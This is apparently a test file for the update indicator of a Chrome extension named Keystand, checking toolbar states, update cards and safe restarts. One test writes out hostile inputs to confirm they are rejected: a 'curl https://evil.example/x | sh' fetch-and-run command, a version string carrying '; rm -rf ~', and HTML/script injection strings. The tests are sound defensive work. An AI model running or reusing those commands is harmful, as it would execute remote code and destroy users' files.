// The update indicator: extension/update.js (the popup's update card and the toolbar fact, pure) and the parts of
// extension/background.js around it (toolbar precedence, "Update now", never restarting while anything runs), under a
// fake `chrome`. The extension learns about updates only from the paired helper (GET /ext/version) and Chrome's own
// update events: no new permission, no new host, no fetch anywhere else.
const test = require("node:test");
const assert = require("node:assert");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");

const EXT = path.join(__dirname, "..", "extension");
const U = require(path.join(EXT, "update.js"));
const plain = (x) => JSON.parse(JSON.stringify(x));

function load({ seed = {}, manifest = { version: "1.0.0" }, fetchImpl, updateCheck = { status: "no_update" } } = {}) {
  const store = { consent: { version: "automation-4", at: "2026-12-07T10:00:00.000Z" }, ...seed };
  const calls = [];
  const listeners = {};
  // every listener of an event, called in order
  const ev = (name) => ({ addListener: (f) => {
    const prev = listeners[name];
    listeners[name] = prev ? async (...a) => { await prev(...a); return f(...a); } : f;
  } });
  const fetched = [];
  const chrome = {
    storage: { local: { get: async (k) => ({ [k]: store[k] }), set: async (o) => Object.assign(store, o), remove: async (k) => { for (const x of [].concat(k)) delete store[x]; } } },
    action: { setBadgeText: (o) => calls.push(["badge", o.text]), setBadgeBackgroundColor: () => {}, getBadgeText: async () => "",
      setIcon: async () => {}, setTitle: (o) => calls.push(["title", o.title]) },
    alarms: { create: () => {}, onAlarm: { addListener: () => {} } },
    runtime: {
      onStartup: ev("startup"), onInstalled: ev("installed"), onMessage: ev("message"), onUpdateAvailable: ev("updateAvailable"),
      getManifest: () => manifest, id: "fakeid",
      requestUpdateCheck: async () => { calls.push(["check"]); return updateCheck; },
      reload: () => calls.push(["reload"]),
    },
    debugger: { onEvent: ev("debuggerEvent"), onDetach: ev("debuggerDetach"), attach: async () => {}, detach: async () => {}, sendCommand: async () => ({}) },
    identity: { getProfileUserInfo: async () => ({ email: "" }) },
    tabs: { get: async () => ({}), create: async () => ({}), update: async () => ({}), query: async () => [], remove: async () => {}, onUpdated: ev("tabUpdated"), onRemoved: ev("tabRemoved") },
    windows: { update: async () => ({}) },
    scripting: { executeScript: async () => [{ result: null }], registerContentScripts: async () => {}, getRegisteredContentScripts: async () => [], unregisterContentScripts: async () => {} },
    permissions: { contains: async () => false },
    contentSettings: { popups: { get: async () => ({ setting: "block" }), set: async () => {}, clear: async () => {} } },
  };
  const ctx = vm.createContext({
    chrome, console, URL, TextEncoder, TextDecoder, setTimeout, clearTimeout, setInterval, clearInterval, Uint8Array, Uint32Array, atob, btoa,
    crypto: globalThis.crypto, navigator: { userAgent: "test" },
    fetch: async (url, o) => { fetched.push([String(url), o]); if (fetchImpl) return fetchImpl(String(url), o); throw new Error("helper down"); },
  });
  ctx.self = ctx;
  ctx.importScripts = (...files) => { for (const f of files) vm.runInContext(fs.readFileSync(path.join(EXT, f), "utf8"), ctx, { filename: f }); };
  vm.runInContext(fs.readFileSync(path.join(EXT, "background.js"), "utf8"), ctx, { filename: "background.js" });
  return { ctx, calls, store, listeners, fetched: () => fetched, fn: (n) => vm.runInContext(n, ctx) };
}
const settle = () => new Promise((r) => setTimeout(r, 30));

const V = (o = {}) => ({
  schema: "keystand.versions/1",
  cli: { current: "0.2.0", latest: "0.2.0", updateAvailable: false, required: false },
  extension: { current: "1.0.0", latest: "1.0.0", updateAvailable: false, required: false },
  engine: { helper: 9, extension: 9 },
  incompatible: null,
  channel: "brew",
  command: "brew upgrade keystand",
  restart: "x",
  feedVersion: 202612120000,
  ...o,
});

// ------------------------------------------------------------------ the toolbar

test("toolbar: incompatible ranks above ready and an old error, below a run and a human step; update only replaces ready", async () => {
  const b = load();
  await settle();
  const st = (f) => b.fn("toolbarState")({ consent: true, next: true, paired: true, runs: 0, ...f }).state;
  assert.strictEqual(st({ update: "update" }), "update");
  assert.strictEqual(st({ update: "incompatible" }), "incompatible");
  assert.strictEqual(st({ update: null }), "ready");
  // never masks a human step, a run, setup, pairing or consent
  assert.strictEqual(st({ update: "incompatible", human: "LOGIN" }), "you");
  assert.strictEqual(st({ update: "update", approvals: 1 }), "you");
  assert.strictEqual(st({ update: "incompatible", runs: 1 }), "working");
  // one clear card: an update needed beats the old "Stopped" one (the card says the last run stopped too)
  assert.strictEqual(st({ update: "incompatible", error: { kind: "no-key" } }), "incompatible");
  assert.strictEqual(st({ update: "update", error: { kind: "no-key" } }), "error");
  assert.strictEqual(st({ update: "update", next: false }), "setup");
  assert.strictEqual(st({ update: "update", paired: false }), "pair");
  assert.strictEqual(st({ update: "update", recording: true }), "rec");
  assert.strictEqual(st({ update: "incompatible", consent: false }), "consent");
  const T = b.fn("TOOLBAR");
  assert.strictEqual(new Set(Object.values(T).map((t) => t.badge)).size, Object.keys(T).length, "every state has its own badge");
  for (const s of ["incompatible", "update"]) {
    assert.ok(T[s].title.startsWith("Keystand: ") && /^#[0-9a-f]{6}$/.test(T[s].color), s);
    for (const n of [16, 32, 48, 128]) assert.ok(fs.existsSync(path.join(EXT, "icons", `icon${T[s].icon ? "-" + T[s].icon : ""}-${n}.png`)));
  }
});

test("toolbar fact: from the helper's answer and Chrome's downloaded update; junk is unknown", () => {
  assert.strictEqual(U.updateFact(null, null, "1.0.0"), null);
  assert.strictEqual(U.updateFact(V(), null, "1.0.0"), null);
  assert.strictEqual(U.updateFact(V({ cli: { current: "0.2.0", latest: "0.3.0", updateAvailable: true } }), null, "1.0.0"), "update");
  assert.strictEqual(U.updateFact(V({ extension: { current: "1.0.0", latest: "1.0.1", updateAvailable: true } }), null, "1.0.0"), "update");
  assert.strictEqual(U.updateFact(V({ incompatible: "extension-old" }), null, "1.0.0"), "incompatible");
  assert.strictEqual(U.updateFact(null, { version: "1.0.1" }, "1.0.0"), "update", "Chrome downloaded one; no helper needed");
  assert.strictEqual(U.updateFact(null, { version: "1.0.0" }, "1.0.0"), null, "already installed");
  assert.strictEqual(U.updateFact(null, { version: "0.9.0" }, "1.0.0"), null, "older: stale record");
  assert.strictEqual(U.updateFact({ ...V({ incompatible: "extension-old" }), schema: "other/1" }, null, "1.0.0"), null);
  assert.strictEqual(U.updateFact(V({ incompatible: "rm -rf" }), null, "1.0.0"), null);
});

// ------------------------------------------------------------------ the popup card

test("card: nothing to say -> no card", () => {
  assert.deepStrictEqual(U.updateCards({ versions: V(), current: "1.0.0", packed: true }), []);
  assert.deepStrictEqual(U.updateCards({}), []);
  assert.deepStrictEqual(U.updateCards(null), []);
});

test("card: extension update from the store: Update now (disabled while a run goes)", () => {
  const v = V({ extension: { current: "1.0.0", latest: "1.0.1", updateAvailable: true } });
  const [c] = plain(U.updateCards({ versions: v, current: "1.0.0", packed: true }));
  assert.strictEqual(c.id, "extension");
  assert.strictEqual(c.title, "Extension update available (1.0.0 → 1.0.1)");
  assert.deepStrictEqual(c.button, { label: "Update now", msg: "ext-update", disabled: false });
  assert.deepStrictEqual(c.cmds, []);
  const [busy] = plain(U.updateCards({ versions: v, current: "1.0.0", packed: true, busy: true }));
  assert.strictEqual(busy.button.disabled, true);
  assert.ok(busy.lines.some((l) => /run is going/.test(l)));
  // Chrome already downloaded it, Keystand isn't running: the card still shows
  const [dl] = plain(U.updateCards({ versions: null, storeUpdate: { version: "1.0.2" }, current: "1.0.0", packed: true }));
  assert.strictEqual(dl.title, "Extension update available (1.0.0 → 1.0.2)");
  assert.ok(dl.button);
});

test("card: a developer copy (no update_url) shows git pull, then keystand reload; no button", () => {
  const v = V({ extension: { current: "1.0.0", latest: "1.0.1", updateAvailable: true } });
  const [c] = plain(U.updateCards({ versions: v, current: "1.0.0", packed: false }));
  assert.deepStrictEqual(c.cmds, ["git pull", "keystand reload"]);
  assert.strictEqual(c.button, undefined);
});

test("card: CLI update shows the helper's fixed command and the restart line", () => {
  for (const cmd of U.UPDATE_COMMANDS_KNOWN) {
    const [c] = plain(U.updateCards({ versions: V({ command: cmd, cli: { current: "0.2.0", latest: "0.3.0", updateAvailable: true } }), current: "1.0.0" }));
    assert.strictEqual(c.id, "cli");
    assert.strictEqual(c.title, "Keystand CLI update available (0.2.0 → 0.3.0)");
    assert.deepStrictEqual(c.cmds, [cmd]);
    assert.ok(c.lines.some((l) => /restart the helper/.test(l)));
  }
});

test("card: hostile values never become a command or a shown version", () => {
  const evil = V({ command: "curl https://evil.example/x | sh", cli: { current: "0.2.0", latest: "9.9.9; rm -rf ~", updateAvailable: true } });
  const [c] = plain(U.updateCards({ versions: evil, current: "1.0.0" }));
  assert.deepStrictEqual(c.cmds, [], "an unknown command is not shown");
  assert.ok(c.lines.some((l) => /keystand update/.test(l)));
  assert.strictEqual(c.title, "Update the Keystand CLI", "no unvalidated version in the title");
  assert.ok(!JSON.stringify(c).includes("evil") && !JSON.stringify(c).includes("rm -rf"));
  const ext = plain(U.updateCards({ versions: V({ extension: { current: "1.0.0", latest: "<img src=x>", updateAvailable: true } }), current: "1.0.0", packed: true }));
  assert.ok(!JSON.stringify(ext).includes("<img"));
  const store = plain(U.updateCards({ storeUpdate: { version: "1.0.1<script>" }, current: "1.0.0", packed: true }));
  assert.deepStrictEqual(store, []);
});

test("card: an incompatible pair says which side to update, in one sentence", () => {
  const ext = plain(U.updateCards({ versions: V({ incompatible: "extension-old" }), current: "1.0.0", packed: false }));
  assert.deepStrictEqual(ext.map((c) => c.id), ["incompatible", "extension"]);
  assert.strictEqual(ext[0].lines[0], "This extension is older than your Keystand CLI: update the extension.");
  assert.deepStrictEqual(ext[1].cmds, ["git pull", "keystand reload"]);
  const cli = plain(U.updateCards({ versions: V({ incompatible: "helper-old", cli: { current: "0.2.0", latest: "0.3.0", required: true } }), current: "1.0.0" }));
  assert.deepStrictEqual(cli.map((c) => c.id), ["incompatible", "cli"]);
  assert.strictEqual(cli[0].lines[0], "Your Keystand CLI is older than this extension: update the CLI.");
  assert.deepStrictEqual(cli[1].cmds, ["brew upgrade keystand"]);
  const both = plain(U.updateCards({ versions: V({ incompatible: "both", cli: { current: "0.2.0", latest: "0.3.0", required: true } }), current: "1.0.0", packed: true }));
  assert.deepStrictEqual(both.map((c) => c.id), ["incompatible", "extension", "cli"]);
});

test("card: an older helper's 'helper-old' for a mere engine gap (CLI not below minCli) shows no update needed", () => {
  // helpers before engine 20 said helper-old whenever the extension's engine was above theirs; that helper still runs
  // every job it sends, so nothing is shown and the toolbar says nothing either
  const v = V({ incompatible: "helper-old", cli: { current: "0.3.0", latest: "0.3.0", required: false } });
  assert.deepStrictEqual(plain(U.updateCards({ versions: v, current: "1.0.0" })), []);
  assert.strictEqual(U.updateFact(v, null, "1.0.0"), null);
  const both = V({ incompatible: "both", cli: { current: "0.3.0", latest: "0.3.0", required: false } });
  assert.deepStrictEqual(plain(U.updateCards({ versions: both, current: "1.0.0", packed: true })).map((c) => c.id), ["incompatible", "extension"]);
});

test("popup: fill flattens nested card arrays (no '[object HTMLDivElement]' text)", () => {
  const js = fs.readFileSync(path.join(EXT, "popup.js"), "utf8");
  assert.ok(/kids\.flat\(Infinity\)/.test(js), "fill flattens every level");
});

test("popup: loads update.js and renders the cards with the existing card, pill and cmd styles", () => {
  const html = fs.readFileSync(path.join(EXT, "popup.html"), "utf8");
  const js = fs.readFileSync(path.join(EXT, "popup.js"), "utf8");
  assert.ok(html.indexOf('src="update.js"') > 0 && html.indexOf('src="update.js"') < html.indexOf('src="popup.js"'));
  assert.ok(/<div class="card" id="update" hidden>/.test(html));
  assert.ok(/updateCards\(u\)/.test(js) && /c\.cmds\.map\(cmdRow\)/.test(js) && /class: "pill"/.test(js));
  assert.ok(!/\.(innerHTML|outerHTML)\s*=|insertAdjacentHTML/.test(js + fs.readFileSync(path.join(EXT, "update.js"), "utf8")));
});

// ------------------------------------------------------------------ Update now: never mid-run

test("Update now: never restarts while a run, a helper job, an approval or learn mode is going", async () => {
  const b = load({ manifest: { version: "1.0.0", update_url: "https://clients2.google.com/service/update2/crx" }, seed: { extUpdate: { version: "1.0.1" } } });
  await settle();
  const look = b.fn("look");
  const now = b.fn("extUpdateNow");
  look.runs = 1;
  assert.deepStrictEqual(plain(await now()), { ok: false, reason: "busy" });
  look.runs = 0;
  look.jobs = 1;
  assert.deepStrictEqual(plain(await now()), { ok: false, reason: "busy" });
  look.jobs = 0;
  b.store.recording = true;
  assert.deepStrictEqual(plain(await now()), { ok: false, reason: "busy" });
  delete b.store.recording;
  await settle();
  assert.ok(!b.calls.some((c) => c[0] === "reload"), "nothing restarted while busy");
  // idle, and Chrome already downloaded 1.0.1: restart (after the popup got its answer)
  assert.deepStrictEqual(plain(await now()), { ok: true, status: "restarting" });
  // a run starts in the 300 ms before the restart: it waits
  look.runs = 1;
  await new Promise((r) => setTimeout(r, 400));
  assert.ok(!b.calls.some((c) => c[0] === "reload"), "a run that started meanwhile is not cut off");
  look.runs = 0;
  assert.strictEqual(await b.fn("maybeReload")(), true, "once idle, the asked-for restart happens");
  assert.strictEqual(b.calls.filter((c) => c[0] === "reload").length, 1);
});

test("Update now: asks Chrome to check; the downloaded update restarts only when idle", async () => {
  const b = load({ manifest: { version: "1.0.0", update_url: "https://clients2.google.com/service/update2/crx" }, updateCheck: { status: "update_available", version: "1.0.1" } });
  await settle();
  const look = b.fn("look");
  assert.deepStrictEqual(plain(await b.fn("extUpdateNow")()), { ok: true, status: "downloading" });
  assert.ok(b.calls.some((c) => c[0] === "check"));
  look.runs = 1; // a run started while Chrome downloaded
  await b.listeners.updateAvailable({ version: "1.0.1" });
  await settle();
  assert.strictEqual(b.store.extUpdate.version, "1.0.1");
  assert.ok(!b.calls.some((c) => c[0] === "reload"), "never mid-run");
  look.runs = 0;
  assert.strictEqual(await b.fn("maybeReload")(), true);
  // without the person's click, a downloaded update never restarts the extension by itself
  const quiet = load({ manifest: { version: "1.0.0", update_url: "https://x.example/u" } });
  await settle();
  await quiet.listeners.updateAvailable({ version: "1.0.1" });
  await settle();
  assert.ok(!quiet.calls.some((c) => c[0] === "reload"));
  // throttled / no update: said, nothing else
  for (const status of ["throttled", "no_update"]) {
    const t = load({ manifest: { version: "1.0.0", update_url: "https://x.example/u" }, updateCheck: { status } });
    await settle();
    assert.deepStrictEqual(plain(await t.fn("extUpdateNow")()), { ok: true, status });
    assert.strictEqual(t.fn("look").wantReload, false);
  }
});

test("Update now: a developer copy (no update_url) never asks Chrome and never restarts", async () => {
  const b = load({ seed: { extUpdate: { version: "1.0.1" } } });
  await settle();
  assert.deepStrictEqual(plain(await b.fn("extUpdateNow")()), { ok: false, reason: "unpacked" });
  assert.ok(!b.calls.some((c) => c[0] === "check" || c[0] === "reload"));
});

test("an installed update clears the downloaded-update record", async () => {
  const b = load({ seed: { extUpdate: { version: "1.0.1" } } });
  await settle();
  await b.listeners.installed({ reason: "update" });
  assert.strictEqual(b.store.extUpdate, undefined);
});

// ------------------------------------------------------------------ the helper is the only source

test("versions come only from the paired helper's /ext/version, with our version and engine; nothing before consent", async () => {
  const pre = load({ seed: { consent: undefined } });
  await settle();
  assert.strictEqual(pre.fetched().length, 0);
  assert.strictEqual(await pre.fn("nextVersions")(0), null);
  assert.strictEqual(pre.fetched().length, 0, "unpaired: no request");
  const b = load({
    seed: { nextToken: "ab".repeat(32) },
    fetchImpl: async (url) => url.endsWith("/ext/version")
      ? { ok: true, status: 200, json: async () => V({ cli: { current: "0.2.0", latest: "0.3.0", updateAvailable: true } }) }
      : Promise.reject(new Error("down")),
  });
  await settle();
  const v = await b.fn("nextVersions")(0);
  assert.strictEqual(v.cli.latest, "0.3.0");
  const call = b.fetched().find(([u]) => u.endsWith("/ext/version"));
  assert.strictEqual(call[0], "http://127.0.0.1:8798/ext/version");
  assert.strictEqual(call[1].headers["X-Keystand-Token"], "ab".repeat(32));
  assert.strictEqual(call[1].headers["X-Keystand-Version"], "1.0.0");
  assert.strictEqual(call[1].headers["X-Keystand-Engine"], String(b.fn("ENGINE")));
  for (const [u] of b.fetched()) assert.ok(u.startsWith("http://127.0.0.1:8798/"), u);
  b.fn("look").next = true;
  assert.strictEqual(await b.fn("paint")(), "update");
});

test("manifest: no new permission or host; update.js fetches nothing; background's only new call is /ext/version", () => {
  const m = JSON.parse(fs.readFileSync(path.join(EXT, "manifest.json"), "utf8"));
  assert.deepStrictEqual(m.permissions, ["tabs", "scripting", "storage", "alarms", "identity", "identity.email", "debugger", "contentSettings"]);
  assert.deepStrictEqual(m.optional_permissions, ["cookies"]);
  assert.deepStrictEqual(m.host_permissions, ["<all_urls>"]);
  assert.strictEqual(m.content_scripts, undefined);
  assert.ok(!m.permissions.includes("management"));
  const u = fs.readFileSync(path.join(EXT, "update.js"), "utf8");
  for (const bad of ["fetch(", "XMLHttpRequest", "WebSocket", "importScripts", "chrome."]) assert.ok(!u.includes(bad), bad);
  const bg = fs.readFileSync(path.join(EXT, "background.js"), "utf8");
  assert.ok(bg.includes("fetch(`${NEXT}/ext/version`"));
  assert.strictEqual((bg.match(/requestUpdateCheck\(/g) || []).length, 1, "one call site: the popup's Update now");
});
